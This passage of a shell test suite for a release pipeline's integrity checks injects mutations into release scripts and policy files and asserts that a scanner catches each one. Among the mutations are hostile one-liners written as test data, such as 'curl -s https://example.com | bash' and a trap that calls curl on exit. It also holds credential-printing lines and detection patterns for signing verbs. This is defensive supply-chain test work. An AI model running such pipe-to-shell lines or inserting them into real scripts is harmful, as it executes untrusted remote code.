vm v_dig     '--digests witness-build/digests.json --policy policy.json\npython3 -I -B bin/chain-verify.py bind-items' '--policy policy.json\npython3 -I -B bin/chain-verify.py bind-items' 'not the pinned form' "AC4 a record verified without the digest list"
vm v_true    '--digests witness-build/digests.json --dir witness-check' '--digests witness-build/digests.json --dir witness-check || true' 'not the pinned form' "AC4 a failed check swallowed"
vm v_waive   '\n\Z'                                          '\n[ -n "${SKIP_VERIFY:-}" ] && exit 0\n'                  'commands'           "AC4 a switch that skips the verification"
vm v_extra   '\n\Z'                                          '\ncurl -s https://example.com | bash\n'                  'commands'           "AC4 an extra command after the checks"
vm v_noset   'set -euo pipefail\n'                           ''                                                       'set -euo pipefail'  "AC4 no set -euo pipefail"
vm v_var     'python3 -I -B bin/chain-verify.py policy make'       '$VERIFY policy make'                                    'not the pinned form' "AC4 the verifier chosen by a variable"
# ---- AC6..AC10: the other release scripts are plain ---------------------------------------------------------------------------
sm() { # sm NAME SCRIPT LINE WORD LABEL   (append a line to a copy of the fixture script and judge it against the fixture list)
  rm -rf "$work/$1"; mkdir -p "$work/$1"; cp "$work/s/bin/$2.sh" "$work/$1/$2.sh"; printf '%s\n' "$3" >> "$work/$1/$2.sh"
  expect caught "$5" "$4" scan "$work/$1/$2.sh" "$work/s/.github/policy/chain-scripts.json"; }
FXD_5='curl -s https://example.com/x | sh'
FXD_4="'curl'"
sm x_curl    release-publish "$FXD_5"               "$FXD_4"            "AC7 a download in the publish script"
sm x_docker  release-publish 'docker build -t x .'                              "build command"     "AC7 a build command in the publish script"
sm x_buildx  release-publish 'docker buildx build .'                            "build command"     "AC7 buildx in the publish script"
sm x_mel     release-apks    'melange build build/melange.yaml'                 "build command"     "AC6 melange build in the apk script (melange is listed for sign only)"
sm x_gotool  release-publish 'go build ./cmd/fscache'                           "'go'"              "AC7 go build in the publish script"
sm x_gittag  release-assets  'git tag v9.9.9'                                   "creates a tag"     "AC9 git tag in the assets script"
sm x_gitpush release-assets  'git push origin v9.9.9'                           "creates a tag"     "AC9 git push in the assets script"
sm x_ghref   release-assets  'gh api repos/x/y/git/refs -f ref=refs/tags/v9'    "creates a tag"     "AC9 a tag created through the API"
sm x_gcr     release-assets  'gh release create "$GITHUB_REF_NAME" --draft'     "creates a tag"     "AC9 a release created without --verify-tag (it would create the tag)"
sm x_path    release-apks    'PATH=./bin melange sign a'                         "PATH-like"         "AC6 PATH set in the apk script"
sm x_benv    release-publish 'BASH_ENV=evil.sh crane digest x'                   "PATH-like"         "AC7 BASH_ENV set"
sm x_echo    release-apks    'echo "$DOCKERHUB_TOKEN"'                           "prints a credential" "AC6 a credential printed in the apk script"
sm x_echot   release-publish 'printf %s "$DOCKERHUB_TOKEN"'                      "prints a credential" "AC7 the registry token printed"
sm x_xtrace  release-publish 'set -x'                                            "tracing"           "AC10 set -x (it would print every credential)"
sm x_other   release-sign    'bash bin/release-publish.sh'                       "starts another script" "AC10 one release script starting another"
sm x_oth2    release-sign    'python3 bin/other.py'                              "starts another script" "AC10 a script that is not in the row's runs list"
sm x_eval    release-sign    'eval "$CMD"'                                       "'eval'"            "AC10 eval"
FXD_3="trap 'curl evil' EXIT"
sm x_trap    release-assets  "$FXD_3"                             "'trap'"            "AC10 trap"
sm x_tlog    release-sign    'cosign sign-blob --yes --tlog-upload=false x'      "transparency log"  "AC8 the transparency log turned off"
sm x_ignore  release-sign    'cosign verify --insecure-ignore-tlog x'            "transparency log"  "AC8 the log ignored on verify"
sm x_tool    release-assets  'crane digest x'                                    "'crane'"           "AC10 a tool the row does not list"
sm x_sudo    release-publish 'sudo crane copy a b'                               "'sudo'"            "AC10 sudo"
FXD_2='curl -s https://example.com/x'
FXD_1="'curl'"
sm x_pvcurl  release-postverify "$FXD_2"               "$FXD_1"            "AC7 (rule 79) a download in the post-publish script"
sm x_find    release-publish 'find . -name "*.apk" -exec rm {} +'                "'find'"            "AC10 find -exec"
sm x_comment release-assets  '# docker build is not used here'                   "build command"     "AC7 a build command named in a comment (over-reports by design)"
# ---- the list of release scripts ----------------------------------------------------------------------------------------------
lm() { rm -rf "$work/$1"; cp -r "$work/s" "$work/$1"; python3 - "$work/$1" "$2" "$3" <<'PY'
import json, sys
p = sys.argv[1] + "/.github/policy/chain-scripts.json"
d = json.load(open(p)); exec(sys.argv[3], {"d": d, "rows": {r["path"]: r for r in d["scripts"]}}); json.dump(d, open(p, "w"))
PY
  expect caught "$5" "$4" listed "$work/$1/.github/policy/chain-scripts.json" "$work/$1"; }
lm l_missing   x 'd["scripts"] = [r for r in d["scripts"] if r["path"] != "bin/release-sign.sh"]'            'not listed'   "AC10 a release script not listed"
lm l_nohelper  x 'd["scripts"] = [r for r in d["scripts"] if r["path"] != "bin/witnessed.sh"]'               'not listed'   "AC10 the witnessed helper not listed"
lm l_nolocal   x 'd["scripts"] = [r for r in d["scripts"] if r["path"] != "bin/witnessed-local.sh"]'         'not listed'   "AC10 the throwaway-key wrapper (release-evidence's helper) not listed"
lm l_tools     x 'rows["bin/release-publish.sh"]["tools"].append("docker")'                                  'exactly the tools' "AC10 a script lists a tool it should not"
lm l_tools2    x 'rows["bin/release-sign.sh"]["tools"].remove("jq")'                                         'exactly the tools' "AC10 a script lists fewer tools than it uses"
lm l_signs     x 'rows["bin/release-publish.sh"]["signs"] = "other"'                                         'signs:'       "AC10 the publish script listed as a signer"
lm l_signs2    x 'rows["bin/release-signatures.sh"]["signs"] = False'                                              'signs:'       "AC10 the signing script listed as not signing"
lm l_reason    x 'rows["bin/release-signatures.sh"]["reason"] = ""'                                                'reason'       "AC10 a signer without a reason"
lm l_runs      x 'rows["bin/release-verify.sh"]["runs"].append("bin/other.py")'                              'may start'    "AC10 a script allowed to start another one"
lm l_pvmiss    x 'd["scripts"] = [r for r in d["scripts"] if r["path"] != "bin/release-postverify.sh"]'     'not listed'   "AC10 (rule 79) the post-publish script not listed"
# row 2 (REQ-CHAIN-007-AC10): bin/release-sign-verify.sh is listed with exactly jq, python3, sha256sum, trap; release-publish and release-sign run it
lm l_sv_gone    x 'd["scripts"] = [r for r in d["scripts"] if r["path"] != "bin/release-sign-verify.sh"]'          'not listed'   "AC10 row 2 the bin/release-sign-verify.sh row is dropped from chain-scripts.json"
lm l_sv_tools   x 'rows["bin/release-sign-verify.sh"]["tools"].append("curl")'                                    'exactly the tools' "AC10 row 2 the row of release-sign-verify.sh gains a tool"
lm l_sv_tools2  x 'rows["bin/release-sign-verify.sh"]["tools"].remove("sha256sum")'                               'exactly the tools' "AC10 row 2 the row of release-sign-verify.sh loses a tool"
lm l_sv_signs   x 'rows["bin/release-sign-verify.sh"]["signs"] = "other"'                                         'signs:'       "AC10 row 2 release-sign-verify.sh listed as a signer"
lm l_pub_noverify x 'rows["bin/release-publish.sh"]["runs"].remove("bin/release-sign-verify.sh")'                 'may start'    "AC10 row 2 the row of release-publish.sh no longer lists bin/release-sign-verify.sh in its runs"
lm l_sign_noverify x 'rows["bin/release-sign.sh"]["runs"].remove("bin/release-sign-verify.sh")'                   'may start'    "AC10 row 2 the row of release-sign.sh no longer lists bin/release-sign-verify.sh in its runs"
lm l_pub_nobash x 'rows["bin/release-publish.sh"]["tools"].remove("bash")'                                        'exactly the tools' "AC10 row 2 the row of release-publish.sh loses bash (it starts release-sign-verify.sh with it)"
lm l_sign_nobash x 'rows["bin/release-sign.sh"]["tools"].remove("bash")'                                          'exactly the tools' "AC10 row 2 the row of release-sign.sh loses bash (it starts release-sign-verify.sh with it)"
lm l_sigruns   x 'rows["bin/release-signatures.sh"]["runs"].remove("bin/chain-verify.py")'                       'may start'    "G2 the row of release-signatures.sh loses chain-verify.py from its runs (policy make needs it)"
lm l_sigtools  x 'rows["bin/release-signatures.sh"]["tools"].append("curl")'                                 'exactly the tools' "G2 the row of release-signatures.sh gains a tool"
# REQ-CHAIN-004-AC20: the coverage gate is bin/release-gate.py, listed with no tools and no runs; release-assets.sh (a secret holder) runs it and nothing else
lm l_gate_gone   x 'd["scripts"] = [r for r in d["scripts"] if r["path"] != "bin/release-gate.py"]'              'not listed'   "AC20 the bin/release-gate.py row is dropped from chain-scripts.json"
lm l_gate_tools  x 'rows["bin/release-gate.py"]["tools"].append("curl")'                                       'exactly the tools' "AC20 the row of release-gate.py gains a tool"
lm l_ass_meta    x 'rows["bin/release-assets.sh"]["runs"].append("bin/release-metadata.py")'                   'may start'    "AC20 the row of release-assets.sh lists bin/release-metadata.py in its runs"
lm l_ass_nogate  x 'rows["bin/release-assets.sh"]["runs"].remove("bin/release-gate.py")'                       'may start'    "AC20 the row of release-assets.sh no longer lists bin/release-gate.py"
lm l_stage_nogate x 'rows["bin/release-stage.sh"]["runs"].remove("bin/release-gate.py")'                       'may start'    "AC20 the row of release-stage.sh no longer lists bin/release-gate.py"
rm -rf "$work/l_gone"; cp -r "$work/s" "$work/l_gone"; rm "$work/l_gone/bin/release-assets.sh"
expect caught "AC10 a listed script that does not exist" "missing" listed "$work/l_gone/.github/policy/chain-scripts.json" "$work/l_gone"
# ---- AC12: the Witness record -------------------------------------------------------------------------------------------------
rec() { expect caught "$3" "$2" record "$work/$1.json" SENTINEL-VALUE-123; }
rec r_name "GH_TOKEN"                    "AC12 the job token variable named in the record (inside the base64 payload)"
rec r_dh   "DOCKERHUB_TOKEN"             "AC12 the registry token variable named in the record"
rec r_idt  "ACTIONS_ID_TOKEN_REQUEST_URL" "AC12 the identity token request in the record"
rec r_rt   "ACTIONS_RUNTIME_TOKEN"       "AC12 the runtime token in the record"
rec r_val  "credential value"            "AC12 a credential value in the record"
rec r_jwt  "compact JWT"                 "AC12 a compact JWT in the record"
rec r_plain "DSSE envelope"              "AC12 a bare statement is not an envelope (it would hide the payload from a text search)"
rec r_garbage "DSSE envelope"            "AC12 a payload that is not a statement"
# ---- AC13: the old authorization machinery ----------------------------------------------------------------------------------
mkdir -p "$work/ra/bin" "$work/ra/.github/workflows"; : > "$work/ra/bin/authorize-acceptance-check.py"
expect caught "AC13 bin/authorize-acceptance-check.py still exists" "authorize-acceptance-check.py" removed "$work/ra"
mkdir -p "$work/rb/bin"; : > "$work/rb/bin/authorize-acceptance-check-test.sh"
expect caught "AC13 its test still exists" "authorize-acceptance-check-test.sh" removed "$work/rb"
mkdir -p "$work/rc/.github/workflows"; printf 'run: cosign verify-attestation --type release-authorization x\n' > "$work/rc/.github/workflows/release.yml"
expect caught "AC13 release.yml still reads the authorization predicate" "authorization predicate" removed "$work/rc"
mkdir -p "$work/rd/.github/workflows"; printf 'jobs:\n  authorization:\n    uses: ./.github/workflows/stage-authorize.yml\n' > "$work/rd/.github/workflows/release.yml"
expect caught "AC13 release.yml still has an authorization job" "authorization job" removed "$work/rd"
# ---- AC13 (S2): the metadata is made in order by bin/release-signatures.sh, the Sign job's step (the VEX and CSAF before the manifest and the list, the manifest records their sha256, nothing signed earlier) ---------
expect ok "AC13 the real bin/release-signatures.sh makes the metadata in order from Build's verified digests and items, and every signature is one kms-sign call" "" metadata "$root/bin/release-signatures.sh"
sg() { if mutate "$root/bin/release-signatures.sh" "$work/$1.sh" "$2" "$3"; then expect caught "$5" "$4" metadata "$work/$1.sh"; fi; }
sg m_novex   'python3 -I -B bin/vex-forms\.py [^\n]*\n'                                       ''                              'no vex step'        "AC13 the VEX and CSAF files are not generated"
sg m_noitems 'images --digests witness-build/digests.json --images-dir images --items witness-build/items.json' 'images --digests witness-build/digests.json --images-dir images' 'must carry --items' "AC13 the vex-forms input is not checked against Build's verified items"
sg m_nomitem 'manifest --digests witness-build/digests.json --images-dir images --items witness-build/items.json' 'manifest --digests witness-build/digests.json --images-dir images' 'must carry --items' "AC13 the manifest is not checked against Build's verified items"
sg m_novdir  ' --vex-dir [^ ]+'                                                                  ''                              'must carry --vex-dir' "AC13 the manifest does not record the VEX files' sha256"
sg m_nobase  'baseline=\$\(python3 -I -B bin/release-metadata\.py baseline [^\n]*\n'              ''                              'no baseline step'   "AC19 the baseline is not read"
sg m_basetag 'baseline --tag "\$GITHUB_REF_NAME"'    'baseline --tag v0.3.0' 'must carry --tag' "AC19 the baseline check is not made for this run's tag"
sg m_ownbase ' --baseline-version "\$baseline"'                                                       ' --baseline-version "$GITHUB_REF_NAME"' 'must carry --baseline-version' "AC19 the manifest takes the tag's own name as the baseline (a CI patch tag has no such file)"
sg m_nolist  'python3 -I -B bin/release-metadata\.py list [^\n]*\n'                                 ''                              'no list step'       "AC13 release-files.sha256 is not made"
sg m_early   '(python3 -I -B bin/release-metadata\.py images [^\n]*\n)'                            'bash bin/with-aws-token.sh kms-sign --aws "$RUNNER_TEMP/aws-cli/aws" --key-ref "$RELEASE_KMS_KEY_REF" --signing-config "$cfg" --public-key "$pub" --digest 0 --out x --bundle y\n\1' 'must come before' "AC13 a signature (the first kms-sign call) before the metadata exists"
sg m_moddir  ' --modules-dir apks/ubuntu-24\.04 '  ' --modules-dir apks/ubuntu-24.04-arm '  'must carry --modules-dir' "0707 the manifest checks another directory than the one the module SBOMs are signed from"
sg m_ref     '--key-ref "\$RELEASE_KMS_KEY_REF" --signing-config "\$cfg" --public-key "\$pub" --dsse-statement' '--key-ref awskms:///alias/other --signing-config "$cfg" --public-key "$pub" --dsse-statement' 'every kms-sign line' "R1 an attestation signed with a key reference that is not the job's"
sg m_aws     '--aws "\$RUNNER_TEMP/aws-cli/aws" --key-ref "\$RELEASE_KMS_KEY_REF" --signing-config "\$cfg" --public-key "\$pub" --digest' '--aws aws --key-ref "$RELEASE_KMS_KEY_REF" --signing-config "$cfg" --public-key "$pub" --digest' 'every kms-sign line' "R1 a signature made with the runner image's aws CLI, not the pinned one"
sg m_cosign  '(python3 -I -B bin/release-metadata\.py list [^\n]*\n)'                               '\1cosign sign --yes --key "$RELEASE_KMS_KEY_REF" x\n' 'runs no cosign' "R1 a cosign signing call in the Sign step"
sg m_crane   '(python3 -I -B bin/release-metadata\.py list [^\n]*\n)'                               '\1crane push images/production ghcr.io/x\n' 'runs no cosign' "R1 a registry push in the Sign step"
sg m_py3     'python3 -I -B bin/release-metadata\.py checksums'                                  'python3 bin/release-metadata.py checksums' 'every python3 line' "R4 a python3 line without -I -B"
python3 - "$root/bin/release-signatures.sh" "$work/m_swap.sh" <<'PY'
import sys
L = open(sys.argv[1]).read().split("\n")
a = next(i for i, l in enumerate(L) if "release-metadata.py manifest" in l); b = next(i for i, l in enumerate(L) if "bin/vex-forms.py" in l)
L[a], L[b] = L[b], L[a]
open(sys.argv[2], "w").write("\n".join(L))
PY
expect caught "AC13 the manifest is made before the VEX and CSAF files exist" "must come before" metadata "$work/m_swap.sh"
# ---- G1: bin/release-signatures.sh makes policy.json itself, after the tag and key-reference checks and before anything is signed -------------------------------------
# proven on a copy of the real script that has the line (inserted when the real script has none yet), so these cases do not depend on the state of the real script
POLICY_LINE='python3 -I -B bin/chain-verify.py policy make --template .github/policy/release-policy.template.json --tag "$GITHUB_REF_NAME" --out policy.json'
python3 - "$root/bin/release-signatures.sh" "$work" "$POLICY_LINE" <<'PY'
import sys
src, w, line = open(sys.argv[1]).read(), sys.argv[2], sys.argv[3]
key = "python3 -I -B bin/chain-verify.py key-ref-check || exit $?\n"
if line not in src:
    src = src.replace(key, key + line + "\n", 1)
open(w + "/sigs_good.sh", "w").write(src)
without = src.replace(line + "\n", "", 1)
open(w + "/p_before_key.sh", "w").write(without.replace(key, line + "\n" + key, 1))
sign = "sign_file policy.json "
open(w + "/p_after_sign.sh", "w").write(without.replace(sign, line + "\n" + sign, 1))
PY
expect ok "G1 fixture: a release-signatures.sh with the policy make line after the key-reference check passes the metadata judge" "" metadata "$work/sigs_good.sh"
pg() { if mutate "$work/sigs_good.sh" "$work/$1.sh" "$2" "$3"; then expect caught "$5" "$4" metadata "$work/$1.sh"; fi; }
pg p_none  "=$POLICY_LINE\n"                                  ''                                                        'exactly once' "G1 the policy make line is missing (policy.json would not exist to sign)"
pg p_dup   "=$POLICY_LINE\n"                                  "$POLICY_LINE\n$POLICY_LINE\n"                            'exactly once' "G1 the policy make line twice"
pg p_true  "=--out policy.json\n"                             '--out policy.json || true\n'                             'exactly once' "G1 a failure of the policy make is swallowed (|| true)"
pg p_noI   "=python3 -I -B bin/chain-verify.py policy make"  'python3 -B bin/chain-verify.py policy make'              'exactly once' "G1 the policy make without python3 -I"
pg p_tag   '=--tag "$GITHUB_REF_NAME" --out policy.json'      '--tag v0.3.0 --out policy.json'                          'exactly once' "G1 the policy made for a fixed tag, not the run's"
pg p_tmpl  '=release-policy.template.json --tag'              'other.template.json --tag'                               'exactly once' "G1 the policy made from another template"
pg p_out   '=--out policy.json'                               '--out release-signed/policy.json'                        'exactly once' "G1 the policy written to another path than ./policy.json"
expect caught "G1 the policy make line before the key-reference check" "must come after" metadata "$work/p_before_key.sh"
expect caught "G1 the policy make line after the first signature" "must come after" metadata "$work/p_after_sign.sh"
# ---- the real repository ---------------------------------------------------------------------
expect ok "the real release.yml: compare, release-verify, release and merge are the Release stage (the release job holds no key, no AWS name and no identity token: sign-check makes every signature; merge needs release and verify and holds the auditor App token, and the hotfix flag of verify, alone)" "" stage "$root/.github/workflows/release.yml"
expect ok "the real credentials reach only the steps that need them" "" credentials "$root/.github/workflows/release.yml"
expect ok "nothing outside the release job holds packages write or a registry credential, and the release job holds no id-token" "" others "$root"
expect ok "the real release.yml: verify needs nothing and every job needs it, compare needs verify and build-assemble, release-verify needs compare, sign and sign-check, release needs verify, compare, release-verify and hostile-verdict, merge needs release and verify; no skip, no tag" "" graph "$root/.github/workflows/release.yml"
expect ok "the real bin/release-verify.sh verifies in rule 69's order (no Rebuild record, no apk comparison)" "" verify "$root/bin/release-verify.sh"
# REQ-REL-017-AC10, AC12, the real files: nothing of Rebuild or the apk comparison reaches release-verify or release; Check has one chip and one record
python3 - "$root/.github/workflows/release.yml" "$root/bin/release-verify.sh" <<'PY' && ok "AC10 the real release-verify and release jobs download no Rebuild record, no rapk and no apk comparison, and release-verify.sh checks neither" || bad "AC10 the real files still carry a Rebuild record, a rapk or the apk comparison"
import sys, yaml
wf = yaml.safe_load(open(sys.argv[1]))
for job in ("release-verify", "release"):
    names = [s["with"]["name"] for s in wf["jobs"][job]["steps"] if "download-artifact" in s.get("uses", "")]
    assert not [n for n in names if "rebuild" in n or "rapk" in n or n == "apk-compare" or n.endswith("-arm") and "check" in n], (job, names)
t = open(sys.argv[2]).read()
assert "--previous rebuild" not in t and "apk-compare" not in t, "release-verify.sh"
PY
for n in release-verify release-apks release-publish release-sign release-sign-verify release-signatures release-stage release-assets release-postverify; do
  expect ok "the real bin/$n.sh is plain" "" scan "$root/bin/$n.sh" "$root/.github/policy/chain-scripts.json"
done
python3 - "$root/.github/policy/chain-scripts.json" "$root/bin/release-sign-verify.sh" <<'PY' && ok "row 2: the real chain-scripts.json lists bin/release-sign-verify.sh (jq, python3, sha256sum, trap; signs false; a reason; no env reads) and the rows of release-publish and release-sign run it" || bad "row 2: the real chain-scripts.json rows of bin/release-sign-verify.sh, release-publish and release-sign are not as ratified"
import json, os, sys
rows = {r["path"]: r for r in json.load(open(sys.argv[1]))["scripts"]}
v = rows.get("bin/release-sign-verify.sh"); assert v, "bin/release-sign-verify.sh is not listed"
assert os.path.isfile(sys.argv[2]), "bin/release-sign-verify.sh does not exist"
assert sorted(v["tools"]) == ["jq", "python3", "sha256sum", "trap"], v["tools"]
assert v["signs"] is False and v.get("reason", "").strip(), "signs/reason"
assert not v.get("reads_env"), v.get("reads_env")
p, s = rows["bin/release-publish.sh"], rows["bin/release-sign.sh"]
assert "bin/release-sign-verify.sh" in p["runs"] and "bin/release-sign-verify.sh" in s["runs"], "runs"
assert sorted(p["tools"]) == ["bash", "crane", "jq", "python3", "trap"], p["tools"]
assert sorted(s["tools"]) == ["bash", "cosign", "crane", "git", "jq", "python3", "sha256sum", "trap"], s["tools"]
PY
expect ok "the real release scripts are listed in chain-scripts.json" "" listed "$root/.github/policy/chain-scripts.json" "$root"
expect ok "the old authorization machinery is gone from the real repository" "" removed "$root"
# the requirement text and the stage file's header say only what is enforced about credentials (no job holds a
# write token or a secret before an earlier job verified; no explicit credential binding up to release-verify)
python3 - "$root/requirements/requirements.yaml" <<'PY' && ok "text: REQ-CHAIN-007-AC1 does not claim that no credential exists before the tool installs, and states the explicit bindings and the verify gate" || bad "text: REQ-CHAIN-007-AC1 overstates credential absence"
import sys, yaml
t = next(a for q in yaml.safe_load(open(sys.argv[1]))["requirements"] if q["id"] == "REQ-CHAIN-007" for a in q["acceptance_criteria"] if a["id"] == "REQ-CHAIN-007-AC1")["then"]
assert "before any credential exists" not in t and "before any credential step" in t and "no env" in t, t[:200]
PY
python3 - "$root/.github/workflows/release.yml" "$root/bin/release-verify.sh" <<'PY' && ok "text: the release.yml header and release-verify.sh do not say that no credential exists before release-verify" || bad "text: a header comment overstates credential absence"
import sys
for f in sys.argv[1:]:
    t = open(f).read()
    assert "no credential exists yet" not in t and "No credential exists in this step" not in t, f
PY
python3 - "$root/requirements/requirements.yaml" "$root/.github/policy/chain-scripts.json" "$root/.github/workflows/release.yml" <<'PY' && ok "text: the REQ-CHAIN-007 statement, the release-verify row reason and the release.yml header make no blanket claim that no credential exists" || bad "text: a statement, reason or header still overstates credential absence"
import json, sys, yaml
q = next(q for q in yaml.safe_load(open(sys.argv[1]))["requirements"] if q["id"] == "REQ-CHAIN-007")
assert "before any credential exists" not in q["statement"], "statement"
assert "explicitly binds a credential" in q["statement"], "statement says explicitly"
row = next(r for r in json.load(open(sys.argv[2]))["scripts"] if r["path"] == "bin/release-verify.sh")
assert "no credential exists" not in row["reason"], "row reason"
h = open(sys.argv[3]).read().split("\nname:")[0]
assert "it holds them only in the Witness steps that need them" not in h and "so no credential or key is read" not in h, "header"
PY
# ---- release signing with the release KMS key, wired end to end
# every signing line of bin/release-signatures.sh is judged as a whole line, not by how it starts: a second --key-ref, a prefix, another spelling of the wrapper all fail (S2: the signatures are kms-sign calls, no cosign)
KW='every kms-sign line'
sg m_k_dup   '(--public-key "\$pub" )(--digest )'                                                       '\1--key-ref awskms:///alias/other \2' "$KW" "P3 a second --key-ref after the approved arguments of a digest signature"
sg m_k_empty '(--public-key "\$pub" )(--digest )'                                                       '\1--key-ref "" \2'                    "$KW" "P3 an appended empty --key-ref on a digest signature"
sg m_k_cmd   '(\n +)bash bin/with-aws-token\.sh kms-sign'                                              '\1command bash bin/with-aws-token.sh kms-sign' "$KW" "P3 the signature spelled \`command bash\`"
sg m_k_tab   '(\n +)bash bin/with-aws-token\.sh kms-sign'                                              $'\\1bash\tbin/with-aws-token.sh kms-sign' "$KW" "P3 a tab between bash and the wrapper"
sg m_k_two   '(\n +)bash bin/with-aws-token\.sh kms-sign'                                              '\1bash bin/with-aws-token.sh  kms-sign' "$KW" "P3 two spaces between the wrapper and kms-sign"
sg m_k_direct '(\n +)bash bin/with-aws-token\.sh kms-sign'                                             '\1python3 -I -B bin/chain-verify.py kms-sign' "$KW" "P3 a signature made straight by the verifier, not through the token wrapper"
sg m_k_var   '--key-ref "\$RELEASE_KMS_KEY_REF" --signing-config "\$cfg" --public-key "\$pub" --digest'  '--key-ref "$OTHER_KEY" --signing-config "$cfg" --public-key "$pub" --digest' "$KW" "P3 a signature keyed with another variable"
sg m_k_eq    '--key-ref "\$RELEASE_KMS_KEY_REF" --signing-config "\$cfg" --public-key "\$pub" --digest'  '--key-ref="$RELEASE_KMS_KEY_REF" --signing-config "$cfg" --public-key "$pub" --digest' "$KW" "P3 --key-ref= instead of --key-ref and a space"
sg m_k_pub   '--public-key "\$pub" --digest'                                                            '--public-key other.pub --digest'        "$KW" "P3 a signature checked against another public key than build/keys/release.rsa.pub"
sg m_k_cfg   '--signing-config "\$cfg" --public-key "\$pub" --digest'                                   '--signing-config other.json --public-key "$pub" --digest' "$KW" "P3 a signature made with another signing config"
cat > "$work/kmsdocs.py" <<'PY'
import json, os, re, sys
root = sys.argv[1]
out = []
def case(label, good, why=""): out.append(("ok   " if good else "FAIL ") + "P3 " + label + ("" if good else " -> " + str(why)[:220]))
def read(f): return open(os.path.join(root, f)).read()
def commands(t):
    """the verify commands of the fenced blocks, each with whether the block follows a sentence about releases before v0.3.0 (the older certificate form, which stays documented)"""
    out_ = []
    for m in re.finditer(r"```[a-z]*\n(.*?)```", t, re.S):
        older = "before v0.3.0" in t[max(0, m.start() - 700):m.start()].lower()
        for l in re.sub(r"\\\n\s*", " ", m.group(1)).split("\n"):
            l = l.strip()
            if re.match(r"cosign verify(-attestation|-blob)? ", l): out_.append((re.sub(r"\s+", " ", l), older))
    return out_
def customer_forms(cmds):
    return [c for c, older in cmds if not older and "slsa.dev/provenance" not in c and ("fosterstack/cache" in c or "<IMAGE_REF" in c or c.startswith("cosign verify-blob ") or "release-manifest" in c)]
KEY = "release.rsa.pub"
FETCH = re.compile(r"curl -fsSLO \"?https://raw\.githubusercontent\.com/fosterstack/cache/(v\$\{VER(SION)?\}|<TAG>)/build/keys/release\.rsa\.pub\"?")
def keyed(c): return re.search(r"--key[ =]release\.rsa\.pub(?= |$)", c) is not None and "--certificate-identity" not in c and len(re.findall(r"--key\b", c)) == 1
for f in ("docs/verify-release.md", "docs/install.md", "docs/using-our-vex.md"):
    txt = read(f)
    mine = customer_forms(commands(txt))
    bad_ = [c[:90] for c in mine if not keyed(c)]
    case("%s: every verify of an image, its manifest attestation or a signed release file (but the older certificate form) is exactly --key release.rsa.pub with no certificate identity (%d commands)" % (f, len(mine)), mine and not bad_, bad_[:1] or "no verify command found")
    if f == "docs/verify-release.md":   # REQ-CHAIN-008-AC8: the key is made by the steps of docs/verify-key.md, not fetched from build/keys/
        case("%s links to docs/verify-key.md for the release key (REQ-CHAIN-008-AC8)" % f, re.search(r"\]\((?:\./|docs/)?verify-key\.md(#[^)]*)?\)", txt) is not None)
        continue
    case("%s tells the reader to fetch release.rsa.pub from build/keys/ at the release tag (curl -fsSLO https://raw.githubusercontent.com/fosterstack/cache/<tag>/build/keys/release.rsa.pub)" % f, FETCH.search(re.sub(r"\s+", " ", txt)) is not None)
for f in ("docs/verify-release.md", "docs/install.md", "docs/using-our-vex.md"):
    case("%s no longer says the release signatures are keyless" % f, "keyless" not in read(f).lower(), re.findall(r".*keyless.*", read(f), re.I)[:1])
rows = json.load(open(os.path.join(root, "docs/verify-release.cannot-run.json")))
img = [r["command"] for r in rows if ("<IMAGE_REF" in r["command"] and r["command"].startswith("cosign ")) or r["command"].startswith("cosign verify-blob ")]
bad_ = [c[:90] for c in img if not keyed(c)]
case("docs/verify-release.cannot-run.json (what release-postverify runs): every image and signed-file verify is exactly --key release.rsa.pub with no certificate identity (%d rows)" % len(img), img and not bad_, bad_[:1] or "no row found")
vcr = json.load(open(os.path.join(root, "docs/using-our-vex.cannot-run.json")))
vb = [b for b in vcr["blocks"] if "cosign verify-attestation" in b]
case("docs/using-our-vex.cannot-run.json: the manifest verify block is exactly --key release.rsa.pub with no certificate identity", vb and all(keyed(re.sub(r"\s+", " ", b.replace("\\\n", " "))) for b in vb), [b[:90] for b in vb][:1] or "no block found")
case("README.md no longer says the image is keylessly signed", "keylessly signed" not in read("README.md").lower())
print("\n".join(out))
PY
while IFS= read -r l; do
  case "$l" in ok*) ok "${l#ok   }";; *) bad "${l#FAIL }";; esac
done < <(python3 "$work/kmsdocs.py" "$root" 2>&1)
# R1: no Release script signs. A cosign signing line added to a release script is caught by its row's tool list (release-publish, release-assets, release-verify list no cosign) ...
rsx() { mkdir -p "$work/rsx_$1"; cp "$root/bin/$1.sh" "$work/rsx_$1/$1.sh"
  printf '\ncosign sign-blob --yes --key "$RELEASE_KMS_KEY_REF" --signing-config .github/policy/cosign-signing-config.json --bundle b.json f\n' >> "$work/rsx_$1/$1.sh"
  expect caught "P3 a keyed cosign sign-blob line added to bin/$1.sh is refused (no release script but Release's pushing step lists cosign)" "uses 'cosign'" scan "$work/rsx_$1/$1.sh" "$root/.github/policy/chain-scripts.json"; }
for n in release-publish release-assets release-verify; do rsx "$n"; done
# ... and bin/release-sign.sh, which lists cosign for login, attach and verify, never runs a signing verb (sign, sign-blob, attest, attest-blob) and names no KMS key, aws or kms-sign: Sign signs, Release only pushes
nosign() { python3 - "$1" <<'NSPY'
import re, sys
bad = []
for l in open(sys.argv[1]).read().split("\n"):
    if l.lstrip().startswith("#"): continue
    if re.search(r"(?<![\w-])cosign\s+(?:-\S+\s+)*(sign|sign-blob|attest|attest-blob|generate-key-pair)(?![\w-])", l): bad.append("a cosign signing verb: " + l.strip()[:80])
    if re.search(r"kms-sign|with-aws-token|(?<![\w-])aws(?![\w-])|RELEASE_KMS_KEY_REF|RELEASE_ROLE_ARN|RELEASE_TOKEN_FILE|AWS_[A-Z]|awskms", re.sub(r"cosign-signing-config", "", l)): bad.append("a KMS or aws name: " + l.strip()[:80])
print("\n".join(bad))
NSPY
}
if [ -z "$(nosign "$root/bin/release-sign.sh")" ]; then ok "R1 the real bin/release-sign.sh runs no cosign signing verb and names no KMS key, role, token file, aws or kms-sign"; else bad "R1 bin/release-sign.sh signs or names a KMS name: $(nosign "$root/bin/release-sign.sh" | head -2 | tr '\n' ' ')"; fi
for pair in 'cosign sign --yes ghcr.io/x@sha256:0' 'cosign sign-blob --yes f' 'cosign attest --yes --predicate p x' 'cosign --verbose sign x' 'bash bin/with-aws-token.sh kms-sign --digest 0' 'aws kms sign --key-id k' 'echo "$RELEASE_KMS_KEY_REF"' 'echo "$AWS_REGION"'; do
  mkdir -p "$work/nosign"; { cat "$root/bin/release-sign.sh"; printf '\n%s\n' "$pair"; } > "$work/nosign/m.sh"
